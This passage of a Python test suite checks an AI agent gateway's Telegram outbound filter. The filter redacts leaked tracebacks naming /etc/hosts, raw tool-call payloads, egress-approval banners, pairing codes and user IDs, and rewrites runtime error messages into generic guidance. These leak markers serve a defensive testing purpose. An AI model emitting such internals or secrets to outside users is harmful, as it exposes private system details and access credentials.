        assert "embedding_provider error" not in result["text"].lower()
        assert "runtime dependency error" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_runtime_profile_memory_error_text_is_rewritten_generic(self):
        """Previously emitted runtime-profile memory text should be normalized to generic guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": (
                    "⚠️ Memory search is unavailable in this runtime profile. "
                    "Switch to a configured embedding-capable profile (for example: scripts/switch_model.sh gemini), "
                    "or configure agents.defaults.memorySearch.provider, then retry."
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "memory search is unavailable in this runtime profile" not in result["text"].lower()
        assert "runtime dependency error" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_memory_provider_guidance_phrase_is_rewritten_generic(self):
        """Memory guidance mentioning agents.defaults.memorySearch.provider should normalize to generic guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": (
                    "Memory search is unavailable in this runtime profile. "
                    "Switch to a configured embedding-capable profile (for example: scripts/switch_model.sh gemini), "
                    "or configure agents.defaults.memorySearch.provider, then retry."
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "agents.defaults.memorysearch.provider" not in result["text"].lower()
        assert "runtime dependency error" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_truncated_model_sentence_is_rewritten_to_active_model_hint(self):
        """Truncated 'current model' replies should be rewritten to deterministic model hint."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "We are currently using the model",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "we are currently using the model" not in result["text"].lower()
        assert "current model:" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_prefixed_model_sentence_is_rewritten_to_active_model_hint(self):
        """Partial model sentence variants should still be rewritten deterministically."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "We are currently using the model in this runtime profile",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "we are currently using the model" not in result["text"].lower()
        assert "current model:" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_memory_provider_error_with_explicit_memory_command_keeps_memory_guidance(self):
        """Explicit memory-search command context should keep memory-specific remediation text."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": (
                    "Memory search is currently unavailable due to an embedding/provider error. "
                    "Please retry the memory search command."
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "memory search is unavailable" in result["text"].lower()
        assert "switch_model.sh" in result["text"]
        assert "switch_model.sh gemini" in result["text"]
        assert "cloud gemini" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_memory_provider_error_hyphen_variant_is_rewritten(self):
        """Hyphenated embedding-provider wording should still trigger rewrite."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "Memory search disabled: embedding-provider error while indexing.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "embedding-provider error" not in result["text"].lower()
        assert "runtime dependency error" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_memory_provider_error_underscore_variant_is_rewritten(self):
        """Underscore-delimited embedding_provider wording should still trigger rewrite."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "Memory search disabled: embedding_provider error while indexing.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "embedding_provider error" not in result["text"].lower()
        assert "runtime dependency error" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_multiturn_block_text_is_normalized_to_protected_notice(self):
        """Collaborator multi-turn disclosure block prose should be normalized."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": (
                    "It seems that your request has been blocked due to security protocols "
                    "regarding multi-turn disclosure risks."
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "multi-turn disclosure" not in result["text"].lower()
        assert "protected by agentshroud" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_high_risk_leakage_text_is_normalized(self):
        """Collaborator outbound text with raw file/trace leakage markers should be blocked."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "Traceback: failed to read /etc/hosts after parsing BOOTSTRAP.md",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert "/etc/hosts" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_form_high_risk_leakage_text_is_normalized(self):
        """Collaborator form payload with raw tool/file leakage markers should be blocked."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": '<function_calls>{"name":"web_fetch","arguments":{}}</function_calls>',
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "function_calls" not in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_caption_tool_payload_is_normalized_json(self):
        """Caption-only payloads should not bypass collaborator leak normalization."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "caption": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["caption"].lower()
        assert "sessions_spawn" not in result["caption"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_form_caption_tool_payload_is_normalized(self):
        """Form caption field should be filtered the same as text/draft/message fields."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "caption": '<function_calls>{"name":"web_fetch","arguments":{}}</function_calls>',
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("caption", "").lower()
        assert "function_calls" not in parsed.get("caption", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_empty_text_with_caption_payload_is_normalized_json(self):
        """Empty text field must not bypass filtering when caption contains tool payload."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "   ",
                "caption": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["caption"].lower()
        assert "sessions_spawn" not in result["caption"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_form_empty_text_with_caption_payload_is_normalized(self):
        """Form payload empty text should not shadow caption filtering."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "",
                "caption": '{"name":"web_fetch","arguments":{"url":"https://weather.com"}}',
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("caption", "").lower()
        assert "web_fetch" not in parsed.get("caption", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_empty_text_with_message_payload_is_normalized_json(self):
        """Empty text field must not bypass filtering when message contains tool payload."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "",
                "message": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["message"].lower()
        assert "sessions_spawn" not in result["message"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_form_empty_text_with_message_payload_is_normalized(self):
        """Form payload empty text should not shadow message filtering."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": " ",
                "message": '<function_calls>{"name":"web_fetch","arguments":{}}</function_calls>',
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("message", "").lower()
        assert "function_calls" not in parsed.get("message", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_empty_text_with_content_payload_is_normalized_json(self):
        """Empty text field must not bypass filtering when content contains tool payload."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "",
                "content": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["content"].lower()
        assert "sessions_spawn" not in result["content"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_form_empty_text_with_content_payload_is_normalized(self):
        """Form payload empty text should not shadow content filtering."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": " ",
                "content": '<function_calls>{"name":"web_fetch","arguments":{}}</function_calls>',
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("content", "").lower()
        assert "function_calls" not in parsed.get("content", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_empty_text_with_draft_payload_is_normalized_json(self):
        """Empty text field must not bypass filtering when draft contains tool payload."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": " ",
                "draft": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["draft"].lower()
        assert "sessions_spawn" not in result["draft"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_form_empty_text_with_draft_payload_is_normalized(self):
        """Form payload empty text should not shadow draft filtering."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "",
                "draft": '<function_calls>{"name":"web_fetch","arguments":{}}</function_calls>',
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("draft", "").lower()
        assert "function_calls" not in parsed.get("draft", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_egress_approval_banner_is_redacted_json(self):
        """Collaborators should not receive internal egress approval banners."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "🌐 Egress Request\nDomain: weather.com:443\nRisk: Yellow\nTool: web_fetch\nID: abc123",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert "egress request" not in result["text"].lower()
        assert "owner-gated" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_egress_approval_banner_is_redacted_form(self):
        """Form payload approval banners must be redacted for collaborators."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "🌐 Egress Request Domain: weather.com:443 Risk: Yellow Tool: web_fetch ID: abc123",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "egress request" not in parsed.get("text", "").lower()
        assert "owner-gated" in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_pairing_code_leakage_is_redacted_json(self):
        """Collaborators should never receive pairing codes or pairing approval commands."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": (
                    "OpenClaw: access not configured.\n\n"
                    "Pairing code: ABC12345\n"
                    "Ask owner to run: openclaw pairing approve telegram ABC12345"
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert "pairing code" not in result["text"].lower()
        assert "openclaw pairing approve telegram" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_pairing_code_leakage_is_redacted_form(self):
        """Form payloads containing pairing secrets must be blocked for collaborators."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "Pairing code: ZYXW9876. openclaw pairing approve telegram ZYXW9876",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "pairing code" not in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_access_not_configured_user_id_leakage_is_redacted_json(self):
        """Collaborators should not receive telegram user-id enrollment leakage text."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": (
                    "OpenClaw: access not configured.\n"
                    "Your Telegram user id: 123456789\n"
                    "Ask owner to approve pairing."
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert "your telegram user id" not in result["text"].lower()
        assert "access not configured" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_access_not_configured_user_id_leakage_is_redacted_form(self):
        """Form payload user-id enrollment leakage should also be blocked."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "OpenClaw: access not configured. Your Telegram user id: 123456789",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "your telegram user id" not in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_sandbox_error_is_rewritten(self):
        """Healthcheck SKILL.md sandbox errors should be rewritten to local-healthcheck guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": (
                    "I apologize, but I am unable to access the healthcheck skill's SKILL.md file "
                    "due to sandbox security restrictions."
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "skill.md" not in result["text"].lower()
        assert "/healthcheck" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_sandbox_error_variant_is_rewritten(self):
        """Wording variants for healthcheck SKILL.md sandbox errors should be rewritten."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": (
                    "I can't access healthcheck SKILL.md because of sandbox security restrictions."
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "skill.md" not in result["text"].lower()
        assert "/healthcheck" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_sandbox_error_with_cannot_is_rewritten(self):
        """'Cannot access' phrasing should be rewritten for healthcheck SKILL.md sandbox messages."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "Cannot access healthcheck skill.md due to sandbox restrictions.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "skill.md" not in result["text"].lower()
        assert "/healthcheck" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_memory_provider_error_is_rewritten_for_json_draft_field(self):
        """Runtime memory provider errors should rewrite when payload uses draft field."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "draft": "Memory search unavailable: embedding provider error while refreshing index.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        text = result.get("draft", "")
        assert "embedding provider error" not in text.lower()
        assert "runtime dependency error" in text.lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_error_is_rewritten_for_json_caption_field(self):
        """Healthcheck SKILL.md sandbox errors should rewrite when payload uses caption field."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "caption": "I can't access healthcheck SKILL.md because of sandbox security restrictions.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        text = result.get("caption", "")
        assert "skill.md" not in text.lower()
        assert "/healthcheck" in text.lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_message_without_sandbox_is_not_rewritten_for_json_caption_field(
        self,
    ):
        """JSON caption field should keep healthcheck SKILL.md text unchanged when sandbox hint is absent."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access healthcheck skill.md from this environment."
        body = json.dumps({"chat_id": "8096968754", "caption": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result.get("caption", "") == original

    @pytest.mark.asyncio
    async def test_memory_provider_error_is_rewritten_for_json_message_field(self):
        """Memory provider runtime errors should rewrite when payload uses message field."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "message": "Memory search unavailable: embedding/provider error while refreshing index.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        text = result.get("message", "")
        assert "embedding/provider error" not in text.lower()
        assert "runtime dependency error" in text.lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_error_is_rewritten_for_json_message_field(self):
        """Healthcheck SKILL.md sandbox errors should rewrite when payload uses message field."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "message": "Cannot access healthcheck skill.md due to sandbox restrictions.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        text = result.get("message", "")
        assert "skill.md" not in text.lower()
        assert "/healthcheck" in text.lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_error_is_rewritten_for_json_content_field(self):
        """Healthcheck sandbox SKILL.md errors should rewrite when payload uses content field."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "content": "Cannot access healthcheck skill.md due to sandbox restrictions.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        text = result.get("content", "")
        assert "skill.md" not in text.lower()
        assert "/healthcheck" in text.lower()

    @pytest.mark.asyncio
    async def test_healthcheck_skill_message_without_sandbox_is_not_rewritten_for_json_content_field(
        self,
    ):
        """JSON content field should keep healthcheck SKILL.md text unchanged when sandbox hint is absent."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access healthcheck skill.md from this environment."
        body = json.dumps({"chat_id": "8096968754", "content": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result.get("content", "") == original

    @pytest.mark.asyncio
    async def test_memory_provider_error_is_rewritten_for_form_payload(self):
        """Embedding/provider memory errors should also be rewritten for urlencoded payloads."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        form_body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "text": (
                    "Memory search is currently unavailable due to an embedding/provider error. "
                    "Please check the embedding provider configuration and retry."
                ),
            }
        ).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        text = result.get("text", [""])[0]
        assert "embedding/provider error" not in text.lower()
        assert "runtime dependency error" in text.lower()

    @pytest.mark.asyncio
    async def test_memory_provider_error_variant_is_rewritten_for_form_payload(self):
        """Embedding provider wording variants should rewrite for urlencoded payloads."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        form_body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "text": "MEMORY SEARCH DISABLED: EMBEDDING_PROVIDER ERROR DURING INDEX BOOT",
            }
        ).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        text = result.get("text", [""])[0]
        assert "embedding_provider error" not in text.lower()
        assert "runtime dependency error" in text.lower()

    @pytest.mark.asyncio
    async def test_memory_provider_error_slash_variant_is_rewritten_for_form_payload(self):
        """Slash-separated embedding/provider wording should rewrite for form payloads."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        form_body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "text": "Memory search unavailable: embedding/provider error from index bootstrap.",
            }
        ).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        text = result.get("text", [""])[0]
        assert "embedding/provider error" not in text.lower()
        assert "runtime dependency error" in text.lower()

    @pytest.mark.asyncio
    async def test_memory_provider_error_hyphen_variant_is_rewritten_for_form_payload(self):
        """Hyphen-separated embedding-provider wording should rewrite for form payloads."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        form_body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "text": "Memory search disabled: embedding-provider error during index bootstrap.",
            }
        ).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        text = result.get("text", [""])[0]
        assert "embedding-provider error" not in text.lower()
        assert "runtime dependency error" in text.lower()

    @pytest.mark.asyncio
    async def test_memory_error_without_embedding_provider_hint_is_not_rewritten(self):
        """Non-embedding memory errors should not be forced into embedding guidance text."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Memory search unavailable: disk read error while opening index."
        body = json.dumps({"chat_id": "8096968754", "text": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result["text"] == original

    @pytest.mark.asyncio
    async def test_memory_error_without_error_keyword_is_not_rewritten(self):
        """Embedding/provider hints without explicit error marker should not trigger rewrite."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = (
            "Memory search unavailable: embedding/provider unavailable during index bootstrap."
        )
        body = json.dumps({"chat_id": "8096968754", "text": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result["text"] == original

    @pytest.mark.asyncio
    async def test_memory_error_without_error_keyword_is_not_rewritten_for_json_message_field(self):
        """JSON message field with embedding/provider hints but no error keyword should remain unchanged."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = (
            "Memory search unavailable: embedding-provider unavailable during index bootstrap."
        )
        body = json.dumps({"chat_id": "8096968754", "message": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result.get("message", "") == original

    @pytest.mark.asyncio
    async def test_healthcheck_skill_error_without_sandbox_hint_is_not_rewritten(self):
        """Healthcheck SKILL messages without sandbox context should not trigger sandbox rewrite."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access healthcheck skill.md from this environment."
        body = json.dumps({"chat_id": "8096968754", "text": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result["text"] == original

    @pytest.mark.asyncio
    async def test_skill_sandbox_message_without_healthcheck_is_not_rewritten(self):
        """Sandbox SKILL.md messages must include healthcheck context before rewrite."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access profile skill.md due to sandbox restrictions."
        body = json.dumps({"chat_id": "8096968754", "text": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result["text"] == original

    @pytest.mark.asyncio
    async def test_healthcheck_sandbox_message_without_skill_md_is_not_rewritten(self):
        """Healthcheck sandbox messages without SKILL.md marker should not trigger rewrite."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access healthcheck diagnostics due to sandbox restrictions."
        body = json.dumps({"chat_id": "8096968754", "text": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result["text"] == original

    @pytest.mark.asyncio
    async def test_skill_sandbox_message_without_healthcheck_is_not_rewritten_for_message_field(
        self,
    ):
        """JSON message field should keep non-healthcheck SKILL.md sandbox text unchanged."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access profile skill.md due to sandbox restrictions."
        body = json.dumps({"chat_id": "8096968754", "message": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result.get("message", "") == original

    @pytest.mark.asyncio
    async def test_healthcheck_skill_message_without_sandbox_is_not_rewritten_for_message_field(
        self,
    ):
        """JSON message field should keep healthcheck SKILL.md text unchanged when sandbox hint is absent."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access healthcheck skill.md from this environment."
        body = json.dumps({"chat_id": "8096968754", "message": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result.get("message", "") == original

    @pytest.mark.asyncio
    async def test_healthcheck_sandbox_message_without_skill_md_is_not_rewritten_for_content_field(
        self,
    ):
        """JSON content field should keep healthcheck sandbox text unchanged when SKILL.md marker is absent."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access healthcheck diagnostics due to sandbox restrictions."
        body = json.dumps({"chat_id": "8096968754", "content": original}).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert result.get("content", "") == original

    @pytest.mark.asyncio
    async def test_memory_error_without_embedding_provider_hint_is_not_rewritten_for_form_payload(
        self,
    ):
        """Form payload non-embedding memory errors should keep original text."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Memory search unavailable: disk read error while opening index."
        form_body = urllib.parse.urlencode({"chat_id": "8096968754", "text": original}).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        assert result.get("text", [""])[0] == original

    @pytest.mark.asyncio
    async def test_memory_error_without_error_keyword_is_not_rewritten_for_form_payload(self):
        """Form payload embedding/provider hints without 'error' should keep original text."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = (
            "Memory search unavailable: embedding-provider unavailable during index bootstrap."
        )
        form_body = urllib.parse.urlencode({"chat_id": "8096968754", "text": original}).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        assert result.get("text", [""])[0] == original

    @pytest.mark.asyncio
    async def test_memory_error_without_error_keyword_is_not_rewritten_for_form_message_field(self):
        """Form message field with embedding/provider hints but no error keyword should remain unchanged."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = (
            "Memory search unavailable: embedding/provider unavailable during index bootstrap."
        )
        form_body = urllib.parse.urlencode({"chat_id": "8096968754", "message": original}).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        assert result.get("message", [""])[0] == original

    @pytest.mark.asyncio
    async def test_healthcheck_skill_error_without_sandbox_hint_is_not_rewritten_for_form_payload(
        self,
    ):
        """Form payload healthcheck SKILL text without sandbox context should keep original text."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access healthcheck skill.md from this environment."
        form_body = urllib.parse.urlencode({"chat_id": "8096968754", "text": original}).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        assert result.get("text", [""])[0] == original

    @pytest.mark.asyncio
    async def test_skill_sandbox_message_without_healthcheck_is_not_rewritten_for_form_caption(
        self,
    ):
        """Form caption should keep non-healthcheck SKILL.md sandbox text unchanged."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access profile skill.md due to sandbox restrictions."
        form_body = urllib.parse.urlencode({"chat_id": "8096968754", "caption": original}).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        assert result.get("caption", [""])[0] == original

    @pytest.mark.asyncio
    async def test_skill_sandbox_message_without_healthcheck_is_not_rewritten_for_form_message(
        self,
    ):
        """Form message should keep non-healthcheck SKILL.md sandbox text unchanged."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        original = "Cannot access profile skill.md due to sandbox restrictions."
        form_body = urllib.parse.urlencode({"chat_id": "8096968754", "message": original}).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        assert result.get("message", [""])[0] == original

    @pytest.mark.asyncio
